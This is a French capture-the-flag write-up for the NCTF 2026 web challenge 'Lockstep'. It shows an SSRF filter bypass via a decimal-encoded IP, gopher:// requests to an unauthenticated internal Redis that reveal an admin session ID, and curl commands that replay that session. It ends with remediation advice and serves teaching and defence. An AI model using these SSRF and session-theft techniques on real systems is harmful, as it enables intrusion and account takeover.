---
title: "NCTF 2026 : Lockstep (SSRF vers Redis vers session admin)"
description: "Une prévisualisation d'URL détournée en SSRF pour lire une session admin dans Redis."
date: 2026-11-30 14:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web / SSRF (~92 pts) |
| **Flag** | `NCTF{905c5332739136d68c8040de}` |
| **Statut** | Chaîne complète reproduite (instance personnelle expirée avant capture ; flag obtenu sur l'instance de la méthodo) |
| **Résolu par** | **5KY11D01** |

---

![Lockstep : aperçu](/assets/img/posts/nctf/nctf-lockstep-01-brief.svg){: .shadow .rounded-10 }


### Write-up de Lockstep

Un espace de travail d'entreprise avec un outil interne de prévisualisation d'URL (le serveur va chercher une page pour toi). L'accès admin est fermé aux membres. Connecté en `amina / welcome2026`, on abuse le fetcher de preview comme une SSRF pour atteindre des services internes, lire la session admin dans un Redis non authentifié, et la rejouer.

> La valeur du flag est propre à chaque joueur ; refaire la chaîne sur ton instance.
{: .prompt-info }

#### Reconnaissance

Le login donne une session utilisateur `sid=usr_19b0c7` ; `/admin` renvoie `403` (rôle évalué côté serveur à chaque requête). L'outil `/preview` est une SSRF claire, et son filtre bloque `localhost`/`127.0.0.1` :

```
http://example.com/ -> HTTP 200
http://127.0.0.1/   -> Hôte bloqué (adresse locale ou privée refusée)
```

#### Contournement et scan interne

Une IP décimale (`127.0.0.1` = `2130706433`) passe le filtre. Scanner les ports internes montre l'app sur `127.0.0.1:8000`, mais `/admin` y reste 403 (contrôle par session, pas par en-tête). Parmi les schémas legacy, seul `gopher://` est accepté (`file`, `dict`, `ftp` rejetés), ce qui permet d'envoyer des octets bruts aux services TCP internes.

#### Le service oublié : Redis

Pinger Redis via gopher :

```bash
curl -sk -b cookies.txt -X POST \
  --data-urlencode "url=gopher://2130706433:6379/_PING%0d%0a" "https://<instance>/preview"
# +PONG
```

Redis est ouvert sur `127.0.0.1:6379` sans mot de passe. Lister les clés, lire la session admin :

```bash
# KEYS *          -> *1 $12 adminsession
# GET adminsession -> $20 adm_7d9f2a8c4b1e6f30
```

Rejouer ce sid sur `/admin` :

```bash
curl -sk -H "Cookie: sid=adm_7d9f2a8c4b1e6f30" "https://<instance>/admin" | grep -oE 'NCTF\{[^}]+\}'
# NCTF{905c5332739136d68c8040de}
```

**Flag :** `NCTF{905c5332739136d68c8040de}`

#### La logique et les failles

Le cœur est une **SSRF** dans le service de preview, et plusieurs failles s'additionnent. (a) Le **filtre SSRF est incomplet** : il bloque `localhost`/`127.0.0.1` mais pas les IP encodées (décimal `2130706433`). (b) Le fetcher autorise le **protocole gopher**, qui envoie des octets bruts à n'importe quel service TCP, pas seulement du HTTP. (c) Un **Redis interne est exposé sans authentification** et stocke le sid de l'admin dans une clé lisible (`adminsession`). SSRF + gopher + Redis non authentifié lit le cookie admin et le rejoue. Le contrôle d'accès de `/admin` est pourtant correct ; c'est le vol du sid via Redis qui le contourne.

#### Comment corriger toutes les failles

- **Durcir le filtre SSRF :** résoudre le nom/IP puis vérifier l'adresse réelle contre une liste de blocage de toutes les plages privées/loopback, en gérant toutes les représentations (décimal, hex, octal, IPv6-mapped). Mieux, une liste blanche de domaines autorisés uniquement.
- **Interdire les schémas dangereux :** n'autoriser que `http`/`https`, bannir `gopher`/`file`/`dict`/`ftp`, et revalider lors des redirections.
- **Sécuriser Redis :** ne pas l'exposer, activer `requirepass` et le protected-mode, l'isoler sur un segment privé, et ne jamais stocker un sid admin en clair sous une clé devinable.
- **Défense en profondeur :** isoler le fetcher avec un filtrage egress, et faire expirer/tourner les sessions pour qu'un sid volé ne reste pas valable.


![Lockstep : exécution](/assets/img/posts/nctf/nctf-lockstep-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
